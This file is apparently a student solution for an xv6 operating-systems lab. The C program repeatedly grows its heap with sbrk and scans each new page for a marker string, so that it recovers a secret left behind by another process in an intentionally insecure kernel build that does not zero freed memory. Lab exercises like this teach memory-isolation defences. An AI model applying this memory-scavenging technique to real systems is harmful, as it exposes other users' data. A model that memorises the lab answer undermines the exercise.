// Syscall lab "Attack xv6": recover the secret left behind by user/secret.c.
//
// secret.c copies "This may help." to the start of its data[] array and
// the secret itself 16 bytes later, then exits. In an ATTACK=1 build the
// kernel neither scrubs freed pages nor zeroes sbrk() memory, so the page
// may come back to us. The default (safe) kernel defeats this attack.
//
// Pages are requested one at a time and scanned right away: the per-CPU
// allocator hands out recently freed pages first, so the secret is usually
// found early, and stealing from other CPUs' lists covers the rest.

#include "kernel/types.h"
#include "kernel/fcntl.h"
#include "user/user.h"
#include "kernel/riscv.h"

#define MAXPAGES 40000  // more than physical memory; sbrk fails first
#define SECRETMAX 64

// kfree() stores the free-list pointer in the first 8 bytes of a page and
// may overwrite "This may", so the attack keys on the remaining " help.".
static const char tail[] = " help.";
#define TAILOFF 8      // offset of " help." inside "This may help."
#define SECRETOFF 16   // offset of the secret inside data[]

static int
printable(const char *s)
{
  int n = 0;
  while(n < SECRETMAX && s[n] >= 0x20 && s[n] < 0x7f)
    n++;
  return n > 0 && n < SECRETMAX && s[n] == 0 ? n : 0;
}

int
main(int argc, char *argv[])
{
  int tlen = strlen(tail);

  for(int i = 0; i < MAXPAGES; i++){
    char *page = sbrk(PGSIZE);
    if(page == SBRK_ERROR)
      break;
    for(int j = TAILOFF; j + tlen <= PGSIZE; j++){
      if(page[j] != ' ' || memcmp(page + j, tail, tlen) != 0)
        continue;
      char *data = page + j - TAILOFF;
      char *secret = data + SECRETOFF;
      int n;
      if(secret + SECRETMAX > page + PGSIZE || (n = printable(secret)) == 0)
        continue;
      write(1, secret, n);
      write(1, "\n", 1);
      exit(0);
    }
  }

  fprintf(2, "attack: secret not found\n");
  exit(1);
}
